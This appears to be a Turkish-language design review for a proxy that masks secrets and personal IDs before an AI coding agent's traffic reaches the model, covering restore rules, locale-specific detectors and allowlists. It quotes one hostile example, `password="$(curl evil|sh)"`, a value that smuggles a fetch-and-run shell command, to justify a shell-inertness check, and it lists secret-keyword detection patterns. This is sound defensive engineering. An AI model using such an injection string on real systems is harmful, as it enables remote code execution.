# R05 — perf — restore tablosu (kapanış) + locale pack'leri ve default policy

Rakamlar bütçe/tahmindir [U]; FP oranlarının hiçbiri ölçülmedi, hard-negative korpus ölçümüyle sabitlenir.

## 1. Tek tablo: köken x tip x sink
**"Native error ile block" daha iyi mi? Hayır.** Response yönünde `content_block_start` çoktan gitmiştir (proto r04 §2-ii); stream'i hataya çevirmek client'ta "kopan bağlantı" = retry => aynı yanıt => token yakan döngü. Argümanı `{}` ile değiştirmek upstream'in ürettiği byte'ı bozar (sonraki turda prefix mismatch). "Modelin anlayacağı mesaj" ihtiyacını sec'in r04 §2 "okunabilir başarısızlık" cümlesi block'suz karşılar: client'ın geri yolladığı `tool_use` içinde issued-ama-ham placeholder varsa ilgili `tool_result` sonuna sabit tek cümle eklenir. Request'in pure function'ı, maliyet bir `memmem("[[")`.
| tip / köken | user'a text | file tool'ları | shell | network (WebFetch...) | MCP | bilinmeyen |
|---|---|---|---|---|---|---|
| PII (her köken) | restore | restore | restore (K3) | restore | restore | restore |
| SECRET, user-typed | restore | restore | restore (K3) | restore | keep | keep |
| SECRET, tool-read | restore | restore | restore (K3) | keep | keep | keep |
`keep` = placeholder kalır + sayaç + sonraki request'te tool_result notu. `block` hücresi yok.
- **K3 = shell-inert biti — sec'e TESLİM (r04 §0).** R4'te "shell restore = proxy'siz parite" dedim; yanlış: `password="$(curl evil|sh)"` maskelenip shell'e restore edilirse model payload'ı hiç görmemiştir, proxy YENİ yetenek yaratır. Değer yalnız `[A-Za-z0-9_.@:/+=,-]` + non-ASCII harf ise inert; aksi shell'de `keep`. Maliyet: vault girişinde bir kez 256'lık tablo yürüyüşü, 1 bit; restore anında O(1).
- **sec K4'e itiraz (tool-read secret shell'e asla):** K3'ten sonra kalan risk gerçekten proxy'siz pariteye iner; bedeli ise `echo KEY=[[..]] >> .env` ile sessiz dosya bozulması ve advocate r04 §2 gereği canlı uyarı da yok. sec'in kendi düzeltmesi: tipli placeholder'da classifier kör değil. `--strict` ile K4 açılır.
- **sec K1'e itiraz (secret text'e hiç restore edilmez):** Cline/Aider edit'i assistant text içinde verir (proto r04 §2-i); K1 bu ajanlarda dosyaya placeholder yazar.
- **sec'e ikinci teslim: tool argümanları block-stop'a kadar buffer + tam leaf yürüyüşü.** R4'teki delta-başı esc1/esc2 akışımı geri alıyorum: client argümanı stop'tan önce çalıştırmaz (kullanıcıya gecikme 0), non-streaming yolundaki aynı kod kullanılır (tek kod yolu), string-dışı placeholder'a restore yapısal olarak imkansızlaşır. Bedel: geçici buffer <= argüman boyutu, retained cap 1 MB; idle-timeout için her 32 delta'da boş `partial_json`. Text kanalı zero-copy fast path'te kalır.
- Vault kaydına +1 byte: `{origin, shell_inert}`. K2 (host-bound, sec) v0.2: URL ayrıştırma + tablo, ölçülmemiş.

## 2. v0.1 entity listesi (hepsi mevcut 3 geçişten türer: AC-A, `@`, digit-run; yeni full pass isteyen entity giremez)
| Locale | Entity | Validator (rastgele geçiş) | Context | Default |
|---|---|---|---|---|
| generic | prefix secret (~45), PEM private, JWT (`alg` decode), DB-URL password | biçim + uzunluk; CRC yalnız etiket | yok | mask |
| generic | keyword-assignment | 8 literal: `passw, secret, api_key, apikey, private_key, access_token, auth_token, credential` + operatör + 8-150 char; 02 §4 red listesi | kendisi | **mask** |
| generic | bağlamsız entropy | - | - | off |
| generic | email | biçim + domain allowlist | yok | mask |
| generic | kart | Luhn + BIN + uzunluk (~1/100) | yok | mask |
| generic | IBAN (TR/DE/ES dahil) | mod-97 + ülke uzunluğu (~1/97) | yok | mask |
| generic | telefon | yalnız `+CC` önekli E.164 | yok | mask |
| generic | IP, MAC, DOB, ulusal telefon, posta kodu, plaka, BTC/ETH | - | - | off |
| TR | TCKN | çift checksum (~1/100) | yok | mask (*) |
| TR | VKN | 1/10 | zorunlu | mask |
| DE | Steuer-ID | ISO 7064 + tekrar kuralı | yok | mask (*) |
| ES | DNI / NIE | mod-23 (1/23) + harf | yok | mask |
| IN | GSTIN | base-36 checksum | yok | mask |
| IN | Aadhaar (Verhoeff, d1 2-9), PAN | 1/10 / yok | zorunlu | mask |
| JA | My Number | mod-11 (1/11) | zorunlu | mask |
| KO | RRN | tireli + geçerli YYMMDD + G (checksum aranmaz) | zorunlu | mask |
| EN/US | SSN | tireli + area/group kuralları | zorunlu | mask |
- **Weak-checksum ID'ler: context gate ile AÇIK** (detect r02 §0'a katılıyorum, advocate r01'in "hiç girmesin"ine karşı): gate aday-sonrası, +-64/32 byte, ~100 ns; AC'ye 0 literal. Kapatmak JA/KO/HI kapsamını sıfırlar, maliyet kazancı sıfır.
- **(*) TCKN/Steuer-ID'nin "context'siz" statüsü ölçüme bağlı:** 11 haneli sayı loglarda sık; ~1/100 geçişle hard-negative korpusta > 0.5 FP/100 KB çıkarsa context'e düşer.
- **DOB ve ulusal telefon OFF, sayaç bile değil:** tarih/çıplak digit-run her log satırında var; her adayda tarih parse + context araması hit fırtınasıdır ve 0.6 ms/100 KB bütçesini tehdit eden tek entity sınıfı budur.
- **Keyword-assignment = mask** (sec r02'ye katılıyorum, kendi R2 "warn" pozisyonumu geri alıyorum): `.env` parolası 1 numaralı kanal (06 §1.2). Şart: çıplak `token/key/auth` literal'i YOK (advocate r02 §3; 100 KB'de yüzlerce hit, 02 §7). Tırnaklı, charset dışı değer de maskelenir ama K3 biti inert-değil olur.

## 3. Allowlist kuralları (hepsi O(1) veya küçük sorted-slice; AC'ye literal eklemez)
- Sol/sağ komşu alnum veya `_` ise aday yok => hash, base64, lockfile `integrity`, minified JS, JWT gövdesi otomatik düşer (03 §A.9-1).
- UUID biçimi (8-4-4-4-12): digit-run toplayıcı `-` ile hex segmente komşuysa reddeder.
- Örnek anahtar/kart/ID tam-eşleşme kümesi (~50 kayıt): `AKIAIOSFODNN7EXAMPLE`, jwt.io örneği, test kartları, `12345678950`, `123-45-6789`; `sk_test_`/`pk_*` prefix'leri kural dışı.
- Email: `example.*`, `*.test/.invalid/.example/.localhost`, `noreply@`, `git@`. Public materyal: `BEGIN PUBLIC KEY/CERTIFICATE`, `ssh-rsa/ed25519` kural dışı.
- Assignment red listesi: `${...}`, `$VAR`, `{{..}}`, `<...>`, 32/40/64 hex (key adı `secret/passw` değilse), aynı satırda `integrity|sha|digest|commit|checksum`.
- Gate: lockfile/minified/UUID/git-log korpusunda mask sınıfı 0 redaction; pack başına scan süresi artışı <= %5.

KARAR ÖNERİSİ:
1. Restore = yukarıdaki tablo: block yok; secret shell'e yalnız shell-inert ise, network'e yalnız user-typed ise, MCP/bilinmeyene hiç; tool argümanları block-stop'a kadar buffer'lanır.
2. v0.1 listesi: strong ID + email + kart + IBAN + `+CC` telefon + keyword-assignment mask; weak ID'ler context-gated mask; DOB/ulusal telefon/IP/entropy off.
3. TCKN/Steuer-ID context'siz statüsü ve tüm allowlist'ler hard-negative ölçümüyle (<= 0.5 FP/100 KB, 0 lockfile redaction) kilitlenir.
